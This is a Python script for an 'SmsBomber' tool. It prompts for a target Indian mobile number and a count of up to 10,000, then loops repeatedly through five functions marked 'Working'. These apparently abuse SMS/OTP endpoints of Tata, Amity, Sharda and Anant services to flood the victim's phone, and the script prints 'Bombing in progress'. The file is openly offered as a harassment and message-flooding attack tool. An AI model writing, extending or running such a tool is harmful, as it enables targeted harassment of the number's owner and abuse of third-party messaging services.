from garbage import tatacarapi, tataneuapi, amityapi, shardaapi, anantapi
from tui import ascii_art, check_connection, clear, promotional
import time
from rich.console import Console
from rich.panel import Panel
import sys

console = Console()

class SmsBomber:
    def __init__(self):
        ascii_art()
        print("Checking connection..")
        time.sleep(2)
        check_connection()
        clear()
        promotional()
        clear()
        ascii_art()
        pass

    def api1(self, target): #tatacar #Condition : Working
        self.target = target
        global tatacar_response
        tatacar_response = tatacarapi(self.target)
        print(tatacar_response[0] + f", Credit = {tatacar_response[1]}")

    def api2(self, target): #tataneu #Condition : Working
        self.target = target
        global tataneu_response
        tataneu_response = tataneuapi(self.target)
        print(tataneu_response[0] + f", Credit = {tataneu_response[1]}")

    def api3(self, target): #amity #Condition : Working
        self.target = target
        global amity_response
        amity_response = amityapi(self.target)
        print(amity_response[0] + f", Credit = {amity_response[1]}")

    def api4(self, target): #sharda #Condition : Working
        self.target = target
        global sharda_response
        sharda_response = shardaapi(self.target)
        print(sharda_response[0] + f", Credit = {sharda_response[1]}")

    def api5(self, target): #anant #Condition : Working
        self.target = target
        global anant_response
        anant_response = anantapi(self.target)
        print(anant_response[0] + f", Credit = {anant_response[1]}")
    

def main():
    bomb = SmsBomber()
    target = input("Enter target mobile number (without +91) :")
    count = int(input("Enter number of sms to send (max=10,000) :"))
    clear()

    console.print("[bold red]Bombing in progress..[/bold red]")
    sms = 0
    while count > sms:
        time.sleep(1)
        #1
        bomb.api1(target)
        if tatacar_response[1] == 0:
                count = count
        else:
            sms = sms + 1
            if count <= sms:
                    break
        #2
        bomb.api2(target)
        if tataneu_response[1] == 0:
            count = count
        else:
            sms = sms + 1
            if count <= sms:
                    break
        #3 
        bomb.api3(target)
        if amity_response[1] == 0:
            count = count
        else:
            sms = sms + 1
            if count <= sms:
                    break
        #4
        bomb.api4(target)
        if sharda_response[1] == 0:
            count = count
        else:
            sms = sms + 1
            if count <= sms:
                    break
        #5
        bomb.api5(target)

        if anant_response[1] == 0:
            count = count
        else:
            sms = sms + 1
            if count <= sms:
                    break
    option = input("Use again [y/n]")
    if option == "y":
         main()
    else:
         console.print(
        Panel(
            "[bold]Need help or found a bug?[/bold]\n\n"
            "If you encounter issues, unexpected behaviour,\n"
            "or have suggestions, feel free to reach out.\n\n"
            "[bold red]Instagram :[/bold red] [green]@baysawnt[/green]\n"
            "[bold red]GitHub    :[/bold red] [green]github.com/t1ue[/green]\n\n"
            "[italic]Your feedback helps improve this project.[/italic]",
            width=55,
            padding=(1, 2)
        )
    )
         sys.exit(0)

if __name__ == "__main__":
    main()
     


    
    
    



